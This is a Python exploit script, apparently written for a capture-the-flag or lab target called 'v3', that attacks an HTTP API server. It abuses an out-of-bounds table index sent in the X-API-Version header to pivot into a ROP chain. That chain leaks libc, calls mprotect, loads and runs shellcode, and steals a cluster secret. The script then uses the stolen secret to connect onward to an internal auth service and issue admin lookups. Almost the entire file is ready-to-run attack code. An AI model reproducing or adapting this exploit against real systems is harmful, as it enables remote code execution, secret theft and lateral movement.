#!/usr/bin/env python3
"""v3 in-process exploit: OOB g_ping_table[api_version] -> g_stack_switches[0]
(front_stack_switch_rdi) pivots into the hex-decoded X-API-Arg buffer.

v3 is full RELRO, so two triggers: (1) leak libc, (2) call mprotect by its real
address, read shellcode, jump. write/read avoid the explicit rcx=0 gadget."""
import os, socket, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
    import v2_inprocess as radio_v2
except Exception:
    import radio, radio_v2
from pwn import context, ELF, p64

context.log_level = "error"; context.arch = "amd64"
_libc_obj = None


def _libc():
    global _libc_obj
    if _libc_obj is None:
        _libc_obj = ELF(os.environ.get("V3_LIBC") or radio.ensure_libc(3), checksec=False)
    return _libc_obj

OFF_DEFAULT_ACTIVE = 0xa1970
REV_MASK           = 0x9E3779B97F4A7C15
G_PING_TABLE       = 0x44a010
G_STACK_SWITCHES   = 0x3f4ec0
PING_INDEX         = (G_STACK_SWITCHES - G_PING_TABLE) // 8
POP_RDI_RBP        = 0x7c393
POP_RSI            = 0x794f7
POP_RAX            = 0x11314b   # pop rax ; pop rbx ; pop rbp ; ret
MOV_RDX_RAX        = 0x78d62
EDX_0x10           = 0xab857
PLT_WRITE          = 0x6C230
PLT_READ           = 0x6CB10
PLT_FCNTL          = 0x6C3C0
PLT_PAUSE          = 0x6C010
PLT_POLL           = 0x6CBA0
GOT_WRITE          = 0x449890
SHELL_ADDR         = 0x44f000
MPROTECT_PAGE      = 0x44f000
FD                 = 7


def _recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            break
        b += c
    return b


class V3:
    def __init__(self, host=None, port=None):
        self.host = host or os.environ.get("RADIO_HOST", "127.0.0.1")
        self.port = int(port or os.environ.get("RADIO_PORT", "8080"))

    def _set_rdx(self, E, v):
        if v == 0x10:
            return p64(E + EDX_0x10)
        return (p64(E + POP_RAX) + p64(v) + p64(0) + p64(0)
                + p64(E + MOV_RDX_RAX) + p64(0) + p64(0) + p64(0))

    def _login(self):
        import requests, time as _t
        B = "http://%s:%d" % (self.host, self.port)
        s = requests.Session(); s.headers["Connection"] = "close"
        u = "v3%d%d" % (int(_t.time() * 1000) % 10**6, os.getpid() % 1000)
        s.post(B + "/register", json={"username": u, "password": "p"}, timeout=10)
        r = s.post(B + "/login", json={"username": u, "password": "p"}, timeout=10)
        rev = r.json()["revision"]; s.close()
        return rev

    def _fire(self, E, chain):
        arg = ("%d:%s" % (len(chain), chain.hex())).encode()
        s = socket.create_connection((self.host, self.port), timeout=10)
        s.sendall(b"GET /api/ping HTTP/1.1\r\nHost: x\r\n"
                  b"X-API-Version: %d\r\nX-API-Arg: %s\r\nConnection: keep-alive\r\n\r\n"
                  % (PING_INDEX, arg))
        return s

    def leak(self):
        rev = self._login(); time.sleep(0.8)
        E = (rev ^ REV_MASK) - OFF_DEFAULT_ACTIVE; self.base = E
        c = (p64(E + POP_RDI_RBP) + p64(FD) + p64(0)
             + p64(E + POP_RSI) + p64(E + GOT_WRITE)
             + self._set_rdx(E, 0x10) + p64(E + PLT_WRITE)
             + p64(0x4141414141414141))  # crash this worker -> master respawns it
        s = self._fire(E, c)
        data = _recvn(s, 16); s.close()
        if len(data) < 8:
            raise RuntimeError("leak failed (%d)" % len(data))
        self.libc = struct.unpack("<Q", data[:8])[0] - _libc().symbols["write"]
        return self.libc

    def stage_shellcode(self, shellcode):
        E = self.base; mprotect = self.libc + _libc().symbols["mprotect"]
        c = p64(E + POP_RDI_RBP) + p64(E + MPROTECT_PAGE) + p64(0)
        c += p64(E + POP_RSI) + p64(0x1000)
        c += self._set_rdx(E, 7) + p64(mprotect)
        # make every candidate fd non-blocking (fd 3 is asio's eventfd and
        # would block a plain read forever), wait, then one read sweep.
        for fd in range(3, 14):
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(4) + self._set_rdx(E, 0x800) + p64(E + PLT_FCNTL)
        c += p64(E + POP_RDI_RBP) + p64(0) + p64(0)
        c += p64(E + POP_RSI) + p64(0)
        c += self._set_rdx(E, 500) + p64(E + PLT_POLL)
        for fd in range(3, 14):
            c += p64(E + POP_RDI_RBP) + p64(fd) + p64(0)
            c += p64(E + POP_RSI) + p64(E + SHELL_ADDR)
            c += self._set_rdx(E, len(shellcode)) + p64(E + PLT_READ)
        c += p64(E + SHELL_ADDR)
        s = self._fire(E, c)
        time.sleep(0.3)
        s.sendall(shellcode)
        s.sendall(b"\xab")
        self.secret = _recvn(s, 64).strip()
        return s


if __name__ == "__main__":
    v = V3()
    print("libc", hex(v.leak()))
    t = v.stage_shellcode(radio_v2.SC2)
    print("shellcode armed")
    print("stolen cluster_secret:", v.secret.decode(errors="replace"))
    ip = radio.auth_ip(radio.find_auth(3))
    t.settimeout(6); t.sendall(socket.inet_aton(ip) + struct.pack("!H", 9001))
    print("connect status", _recvn(t, 1))
    t.sendall(radio.rpc_frame(v.secret, 1, 5, b"admin" + b"\x00" * 27, rid=1))
    hdr = _recvn(t, 56); plen = struct.unpack("<I", hdr[12:16])[0]
    print("LOOKUP resp", (_recvn(t, plen) if plen else b"").hex())
